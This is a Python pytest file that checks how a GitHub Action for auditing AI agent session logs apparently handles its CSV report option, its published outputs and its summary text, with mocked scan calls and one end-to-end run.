def test_scan_command_includes_csv_path() -> None:
    command = action.scan_command(["a.jsonl"], action.Inputs(csv="out/findings.csv"))
    assert "--csv=out/findings.csv" in command
    assert command[-3:] == ["--csv=out/findings.csv", "--", "a.jsonl"]


def test_scan_command_omits_csv_when_empty() -> None:
    command = action.scan_command(["a.jsonl"], action.Inputs())
    assert not any(arg.startswith("--csv") for arg in command)


def test_output_values_include_csv_path() -> None:
    values = action.output_values(action.empty_counts(), action.EXIT_OK, "out/findings.csv")
    assert values["csv-path"] == "out/findings.csv"
    # existing keys remain stable
    assert values["exit-code"] == "0"
    assert values["findings"] == "0"


def test_output_values_default_csv_path_is_empty() -> None:
    values = action.output_values(action.empty_counts(), action.EXIT_OK)
    assert values["csv-path"] == ""


def test_main_passes_csv_to_scan_and_publishes_output(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    csv_path = str(tmp_path / "findings.csv")
    env = {
        "INPUT_PATH": "/tmp/sessions/a.jsonl",
        "INPUT_CSV": csv_path,
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return completed(cmd, 0, counts_json())

    assert action.main(env=env, run=run, out=io.StringIO(), err=io.StringIO()) == 0
    # First call: summary scan (no --csv; summary+csv are incompatible in CLI).
    summary_scan = calls[0]
    assert "--summary" in summary_scan
    assert not any(arg.startswith("--csv") for arg in summary_scan)
    # Second call: csv report output.
    csv_scan = calls[1]
    assert "--quiet" in csv_scan
    assert f"--csv={csv_path}" in csv_scan
    assert "--summary" not in csv_scan
    values = outputs(output)
    assert values["csv-path"] == csv_path
    assert values["exit-code"] == "0"
    # summary stays aggregate-only
    summary_text = summary.read_text()
    assert "Aggregate counts only" in summary_text
    assert csv_path not in summary_text


def test_main_publishes_csv_path_on_no_changes(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    csv_path = "reports/findings.csv"
    env = {
        "INPUT_BASE": "base",
        "INPUT_CSV": csv_path,
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }

    def run(cmd, **kwargs):
        return completed(cmd, 0, b"README.md\0")

    assert action.main(env=env, run=run, out=io.StringIO(), err=io.StringIO()) == 0
    values = outputs(output)
    assert values["csv-path"] == csv_path
    assert values["sessions"] == "0"
    assert "nothing to audit" in summary.read_text()


def test_main_publishes_csv_path_on_error(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    csv_path = "reports/findings.csv"
    err = io.StringIO()
    env = {
        "INPUT_CHANGED": "false",
        "INPUT_CSV": csv_path,
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }

    code = action.main(
        env=env,
        run=lambda *args, **kwargs: pytest.fail("must not run"),
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert outputs(output)["csv-path"] == csv_path
    assert outputs(output)["exit-code"] == "1"


def test_main_writes_csv_report_end_to_end(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    csv_path = tmp_path / "findings.csv"
    env = {
        "INPUT_PATH": str(FIXTURES / "claude_code_suspicious.jsonl"),
        "INPUT_FAIL_ON": "high",
        "INPUT_CSV": str(csv_path),
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }

    code = action.main(env=env, run=run_cli, out=io.StringIO(), err=io.StringIO())
    assert code == action.EXIT_FINDINGS
    values = outputs(output)
    assert values["csv-path"] == str(csv_path)
    assert int(values["findings"]) >= 1
    assert csv_path.exists()
    rows = csv_path.read_text(encoding="utf-8").splitlines()
    assert rows[0] == "rule_id,title,severity,category,source,session,path,line,evidence"
    assert len(rows) > 1
